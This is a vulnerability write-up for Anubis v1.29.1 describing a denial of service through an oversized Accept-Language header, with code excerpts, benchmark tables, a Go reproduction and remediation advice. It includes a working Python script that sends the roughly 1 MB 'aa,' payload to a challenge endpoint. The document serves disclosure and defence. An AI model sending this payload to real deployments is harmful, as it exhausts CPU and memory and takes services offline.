# Anubis v1.29.1: Dependency Findings 2 (`Accept-Language` `x/text`/`go-i18n` Amplification)

Companion to:

* [anubis-challenge-policy-binding.md](anubis-challenge-policy-binding.md)
* [anubis-additional-findings.md](anubis-additional-findings.md)
* [anubis-additional-findings-2.md](anubis-additional-findings-2.md)
* [anubis-additional-findings-3.md](anubis-additional-findings-3.md)
* [anubis-dependency-findings.md](anubis-dependency-findings.md)

Target: `TecharoHQ/anubis` `v1.29.1` (`1b50fc19`). Verified against the isolated
copy at `/tmp/opencode/anubis-audit` using `golang.org/x/text@v0.43.0` and
`github.com/nicksnyder/go-i18n/v2@v2.6.1` from `anubis-dep/`. The target checkout
was left untouched.

| # | Finding | Severity | Preconditions |
|---|---|---|---|
| 1 | A single unauthenticated `Accept-Language` header containing many valid but unsupported language tags makes `language.ParseAcceptLanguage` and Anubis's per-request `go-i18n` localizer construction allocate hundreds of MB and burn seconds of CPU. The default challenge path builds the localizer three times and calls `T()` more than a dozen times, all scanning the full attacker-supplied tag list. | Medium–High (unauthenticated remote CPU/memory exhaustion; High when Anubis is directly reachable or the front proxy permits near-1 MiB headers) | Default/valid policy that returns a challenge (for example the default `proofofwork` challenge); `FORCED_LANGUAGE` unset (the default); request header size permitted by the deployment (Go's default server cap is 1 MiB; smaller proxy header caps reduce the amplification proportionally) |

## Summary

`golang.org/x/text/language.ParseAcceptLanguage` caps only the number of
hyphens in the header, not the number of comma-separated entries or the total
size:

```go
// anubis-dep/go/golang.org/x/text@v0.43.0/language/parse.go:160-171
func ParseAcceptLanguage(s string) (tag []Tag, q []float32, err error) {
    ...
    if strings.Count(s, "-") > 1000 {
        return nil, nil, errTagListTooLarge
    }
```

A header consisting of one repeated, syntactically valid two-letter language
tag (for example `aa` repeated 349,000 times, about 1.047 MB) therefore parses
successfully into 349,001 tags. `aa` is accepted by `x/text`, is absent from
Anubis's locale bundle, and contains no hyphens, so the only length guard is
never triggered.

Anubis passes every parsed tag to `i18n.NewLocalizer`:

```go
// lib/localization/localization.go:91-112
tags, _, err := language.ParseAcceptLanguage(acceptLanguage)
...
langs := make([]string, 0, len(tags)*2+1)
for _, tag := range tags {
    langs = append(langs, tag.String())
    base, _ := tag.Base()
    if base.String() != tag.String() {
        langs = append(langs, base.String())
    }
}
langs = append(langs, "en")
return i18n.NewLocalizer(ls.bundle, langs...)
```

`go-i18n` then calls `language.ParseAcceptLanguage` a second time for every
individual string in `langs` and stores the result in `Localizer.tags`:

```go
// anubis-dep/go/github.com/nicksnyder/go-i18n/v2@v2.6.1/i18n/localizer.go:34-51
func NewLocalizer(bundle *Bundle, langs ...string) *Localizer {
    return &Localizer{
        bundle: bundle,
        tags:   parseTags(langs),
    }
}

func parseTags(langs []string) []language.Tag {
    tags := []language.Tag{}
    for _, lang := range langs {
        t, _, err := language.ParseAcceptLanguage(lang)
        if err != nil {
            continue
        }
        tags = append(tags, t...)
    }
    return tags
}
```

Every `Localizer.Localize`/`T` call runs the bundle matcher over the complete
tag slice:

```go
// localizer.go:193
_, i, _ := l.bundle.matcher.Match(l.tags...)
```

Because none of the attacker's `aa` tags matches a supported Anubis locale, the
matcher scans the whole list on every `T()` call. (The default fallback `en`
is appended at the end, so it is reached only after all attacker tags have been
visited.) The same scan happens independently on every localization call.

## Why one request is amplified

The default challenge path constructs a fresh localizer several times in one
request:

1. `Server.checkRules` constructs a localizer before the rule switch, even when
   the selected rule is `RuleChallenge` and this localizer is not used
   (`lib/anubis.go:455`).
2. `Server.RenderIndex` constructs a second localizer (`lib/http.go:292`).
3. The challenge implementation constructs a third localizer in `Issue`:
   `lib/challenge/proofofwork/proofofwork.go:32` (the same pattern exists in
   `preact.go:62`, `wasm.go:49`, and `metarefresh.go:48`).

The rendered challenge template then calls `T()` on those localizers repeatedly
(about a dozen calls across `checkRules`/`RenderIndex`/challenge templates).
Each `T()` call against an unsupported tag list is O(number of tags).

The values below are from a local benchmark against the actual Anubis
`localization` package and dependency versions in the isolated copy.

| `Accept-Language` payload | Header bytes | One `GetLocalizerFromRequest` | Time per `T()` call | Notes |
|---|---:|---:|---:|---|
| `aa,` × 50,000 + `aa` | 150,002 | 123 ms, 43 MB allocated | ~3.0 ms | Amplification is already visible at moderate header sizes |
| `aa,` × 300,000 + `aa` | 900,002 | 680 ms, 267 MB allocated | ~16 ms | |
| `aa,` × 349,000 + `aa` | 1,047,002 | 761 ms per localizer (3 builds: 2.284 s) | ~20.8 ms (13 calls: 270 ms) | Simulates the default challenge path: 3 builds + 13 `T()` calls = **2.554 s CPU and ~890 MB cumulative allocations** in one request |

A control request with a 1,047,002-byte `Accept-Language` header was accepted
and handled by a default Go `net/http` server (status 200), showing that the
payload fits under Go's default 1 MiB header limit. Maximum RSS for the
simulation was about 141 MB; under concurrency, cumulative allocations and GC
pressure multiply, and a handful of simultaneous requests can exhaust memory or
saturate CPU.

## Preconditions and caveats

* `FORCED_LANGUAGE` must be unset. When it is set, `GetLocalizer` ignores the
  request header.
* Any policy path that issues a challenge is sufficient; no cookie, challenge
  solution, or other authentication is needed. The default policy's normal
  browser rule produces a `proofofwork` challenge.
* A front proxy that rejects headers above a smaller limit will cap the
  amplification. The default Go server limit is 1 MiB; proxies with 8–16 KB
  header limits are much less affected, while direct exposure or proxies with
  default/permissive header limits allow the full payload. The attack remains
  proportional to the largest accepted header.
* This is a denial-of-service issue, not a policy bypass or memory disclosure.

## Verified reproduction

The following reproduces the three localizer constructions and thirteen
localization lookups performed by a default challenge request. It was run in
`/tmp/opencode/anubis-audit` with `GOFLAGS=-mod=mod go run`:

```go
package main

import (
    "fmt"
    "net/http/httptest"
    "runtime"
    "strings"
    "time"

    "github.com/TecharoHQ/anubis/lib/localization"
)

func main() {
    lang := localization.NewLocalizationService()
    hdr := strings.Repeat("aa,", 349000) + "aa"
    req := httptest.NewRequest("GET", "/", nil)
    req.Header.Set("Accept-Language", hdr)

    runtime.GC()
    var m0, m1 runtime.MemStats
    runtime.ReadMemStats(&m0)

    t0 := time.Now()
    var sl *localization.SimpleLocalizer
    for i := 0; i < 3; i++ { // checkRules, RenderIndex, proofofwork.Issue
        sl = &localization.SimpleLocalizer{
            Localizer: lang.GetLocalizerFromRequest(req),
        }
    }
    t1 := time.Now()
    for i := 0; i < 13; i++ {
        _ = sl.T("loading")
    }
    t2 := time.Now()

    runtime.ReadMemStats(&m1)
    fmt.Printf("bytes=%d build3=%v T13=%v total=%v alloc=%dMB\n",
        len(hdr), t1.Sub(t0), t2.Sub(t1), t2.Sub(t0),
        (m1.TotalAlloc-m0.TotalAlloc)>>20)
}
```

Observed output:

```text
bytes=1047002 build3=2.284097774s T13=270.149694ms total=2.554247468s alloc=890MB
```

An end-to-end HTTP proof can send the same header on a challenge-triggering GET
request, for example:

```python
import socket

payload = b"aa," * 349000 + b"aa"
req = (
    b"GET / HTTP/1.1\r\n"
    b"Host: anubis.example\r\n"
    b"User-Agent: Mozilla/5.0\r\n"
    b"Accept-Encoding: gzip\r\n"
    b"Accept-Language: " + payload + b"\r\n"
    b"Connection: close\r\n\r\n"
)
with socket.create_connection(("anubis.example", 80)) as s:
    s.sendall(req)
    print(s.recv(4096))
```

## Remediation notes

* Bound the parsed tag count as well as the header length in
  `GetLocalizerFromRequest`: reject or truncate to a small maximum (for
  example, 16–32 tags / 4 KiB) before constructing the localizer.
* Deduplicate language tags and avoid the quadratic re-parsing in
  `go-i18n.NewLocalizer`; passing one comma-separated string or a bounded tag
  list avoids re-parsing every tag.
* Avoid constructing unnecessary localizers on the challenge path (for example,
  in `checkRules` when the rule is `Challenge`).
* Upstream, `x/text` should cap comma-separated tag count/total input length,
  and `go-i18n` should not call `ParseAcceptLanguage` for every already-split
  tag string.

## Correction to earlier dependency notes

The follow-up section of
[anubis-dependency-findings.md](anubis-dependency-findings.md) previously said
that `x/text` `ParseAcceptLanguage` "limits list length and returns errors
quickly" and that long `Accept-Language` tags were not exploitable. That limit
only counts hyphens (`strings.Count(s, "-") > 1000`); repeated valid tags
without hyphens bypass it, as shown above.
